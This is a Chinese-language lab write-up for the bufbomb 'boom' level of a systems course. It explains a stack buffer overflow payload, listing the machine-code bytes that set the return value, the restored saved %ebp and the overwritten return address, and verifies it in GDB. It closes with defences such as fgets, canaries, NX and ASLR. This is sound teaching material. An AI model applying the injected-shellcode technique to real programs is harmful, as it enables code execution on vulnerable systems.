# boom（扩展）：返回值正确就能证明函数正确吗？

[实验五](../实验五.pdf)的扩展题 boom 对应[缓冲区溢出攻击实验说明](../materials/题目_缓冲区溢出攻击.pdf)的 Level 4。前几关跳走之后都不再返回调用者；这一关要让 `getbuf` 像正常返回一样把 cookie 交给 `test`，并让调用者完成后面的检查。恢复返回值、恢复 `%ebp` 和恢复栈位置是三个不同的动作。下面的地址、寄存器和运行结果来自 2026-12-26 的 SSH 复核，userid 为仓库默认的 `20241003223`，cookie 为 `0x6a64d17e`。命令都在 `labs/lab05` 目录运行。

## 1. 先读 `test` 在 `getbuf` 返回后检查哪些值

```sh
objdump -M att --no-show-raw-insn --disassemble=test materials/bufbomb
```

```asm
08049571 <test>:
 8049577: call   80499c8 <uniqueval>
 804957c: mov    %eax,-0x10(%ebp)
 804957f: call   8049c3e <getbuf>
 8049584: mov    %eax,-0xc(%ebp)
 8049587: call   80499c8 <uniqueval>
 804958c: mov    %eax,%edx
 804958e: mov    -0x10(%ebp),%eax
 8049591: cmp    %eax,%edx
 8049593: je     80495a7 <test+0x36>
 ...
 80495a7: mov    -0xc(%ebp),%edx
 80495aa: mov    0x804d1a0,%eax
 80495af: cmp    %eax,%edx
 80495b1: jne    80495d5 <test+0x64>
 80495b6: push   -0xc(%ebp)
 ...
 80495c9: push   $0x4
 80495cb: call   8049dbb <validate>
 ...
 80495ea: ret
```

`test` 在 `0x804957f` 调用 `getbuf`，正常返回地址是 `0x8049584`。它先把 `%eax` 存到 `-0xc(%ebp)` 当作 `val`。然后再次调用 `uniqueval()`，与调用前的局部变量 `-0x10(%ebp)` 比较；不相等就走 `Sabotaged!` 分支。只有这一步相等，才比较 `val` 与 `0x804d1a0` 处的 cookie：相等打印 `0x804b159` 处的 `"Boom!: getbuf returned 0x%x\n"` 并调用 `validate(4)`，不等打印 `0x804b176` 处的 `"Dud: getbuf returned 0x%x\n"`。

因此只把 `%eax` 改成 cookie 不够：`%ebp` 必须让 `test` 还能访问自己的局部变量，保存的栈位置也要回到 `call getbuf` 刚返回时的状态。

## 2. 恢复 `%ebp`，再把返回地址指向缓冲区

这一关仍在缓冲区里放一小段机器码。`getbuf` 的缓冲区起点是 `0x55683359`，到返回地址是 107 字节。上一关把偏移 103–106 填成四个 `A`，`leave` 会把它们弹进 `%ebp`；这一关要在同样的四个字节写回调用者的 `%ebp = 0x556833e0`：

| 偏移 | 内容 | 作用 |
|---:|---|---|
| 0–10 | `b8 7e d1 64 6a`、`68 84 95 04 08`、`c3` | `mov $0x6a64d17e,%eax`；`push $0x08049584`；`ret` |
| 11–102 | `0x90`（NOP） | 填到保存的 `%ebp` 前 |
| 103–106 | `e0 33 68 55` | 调用者的 `%ebp = 0x556833e0` |
| 107–110 | `59 33 68 55` | 返回地址改成缓冲区首地址 `0x55683359` |

`getbuf` 的 `leave` 从偏移 103 取出 `0x556833e0` 放进 `%ebp`，`ret` 从偏移 107 取出缓冲区首地址，跳到那里的机器码。代码把 cookie 放入 `%eax`，把 `0x8049584`（`test` 中 `call getbuf` 的下一条指令）压栈，再用 `ret` 跳回去。此时 `%esp` 也回到 `test` 期望的位置，`test` 会像正常返回一样执行 `mov %eax,-0xc(%ebp)`。

`0x08049584` 不是 `getbuf` 的入口，也不是 `test` 的函数开头；它正是返回地址，返回后要执行的那条指令。这里的 `0x55683359` 和 `0x556833e0` 来自这次默认 userid 的构建。

## 3. 用 `bufbomb` 验证

```sh
cd labs/lab05
make -B build/t05-boom.hex
materials/hex2raw < build/t05-boom.hex > /tmp/lab05-boom.raw
./materials/bufbomb -u 20241003223 < /tmp/lab05-boom.raw
echo "exit=$?"
```

```text
Userid: 20241003223
Cookie: 0x6a64d17e
Type string:Boom!: getbuf returned 0x6a64d17e
VALID
NICE JOB!
exit=0
```

`Boom!` 行说明 `uniqueval` 的复查通过，并且 `val == cookie`；后面出现 `VALID` 与 `NICE JOB!`，说明 `validate(4)` 被调用。只看 `%eax`、只看退出码都不够：失败分支也可能以 0 退出。

## 4. 在 GDB 里看 `%ebp` 和返回地址是否恢复

在 `Gets` 返回之后、回到 `test` 的 `0x8049584`、以及 `uniqueval` 复查后的 `0x8049591` 各设一个断点：

```gdb
set pagination off
break *0x8049c50
break *0x8049584
break *0x8049591
run -u 20241003223 < /tmp/lab05-boom.raw
x/2wx $ebp
continue
p/x $eax
p/x $ebp
x/wx $ebp-0x10
continue
p/x $edx
p/x $eax
continue
```

关键输出：

```text
Breakpoint 1, 0x08049c50 in getbuf ()
0x556833c0 <_reserved+1033152>:	0x556833e0	0x55683359
Breakpoint 2, 0x08049584 in test ()
$1 = 0x6a64d17e
$2 = 0x556833e0
0x556833d0 <_reserved+1033168>:	0x002b6484
Breakpoint 3, 0x08049591 in test ()
$3 = 0x2b6484
$4 = 0x2b6484
```

第一处 `$ebp = 0x556833c0`，从 `$ebp` 开始的两个四字节是保存的 `%ebp = 0x556833e0` 和返回地址 `0x55683359`。第二处已经回到 `test` 的 `0x8049584`：`%eax` 是 cookie，`%ebp` 恢复成 `0x556833e0`，`-0x10(%ebp)` 里的 `local` 还在原地址。第三处 `%edx` 和 `%eax` 都等于 `local` 的 `0x2b6484`，随后的比较不会进入 `Sabotaged!`。这个数每次运行可能不同，因为 `uniqueval` 用进程号作为随机数种子；关键是同一进程里的两次结果相等。

## 5. 只把 `%eax` 写成 cookie，为什么不能通过

把上面第二处断点时的 `$ebp` 与第一处之前调用者的 `%ebp` 比较：`test` 后面还要用 `%ebp` 访问 `-0xc` 和 `-0x10`。如果偏移 103 仍填着 `0x41414141`，`0x8049584` 的 `mov %eax,-0xc(%ebp)` 会写到无效地址，后面的 `uniqueval` 复查也没有可用的帧。因此这一关不是“让函数返回一个正确的数”，而是让调用者以为 `getbuf` 正常返回了。

从防御角度看，`getbuf` 仍使用不检查长度的 `Gets`。`volatile int local` 只是程序在调用前后比较自己保存的值，不是编译器插入的栈金丝雀，也不能阻止越界写入。把 `Gets` 换成 `fgets` 加长度检查能直接阻止覆盖；栈金丝雀能在函数返回前发现保存的 `%ebp` 和返回地址被改过；撤销缓冲区映射的 `PROT_EXEC` 能阻止这段栈上的机器码执行；PIE 和 ASLR 会让写死的 `0x55683359`、`0x556833e0` 失效。它们各自阻挡一个环节，不能只靠“返回值看起来正确”判断安全。

[源码](make_payload.py) · [配套说明](../details/t05-boom.md) · [上题](../t04-rumble/README.md) · [实验目录](../README.md)
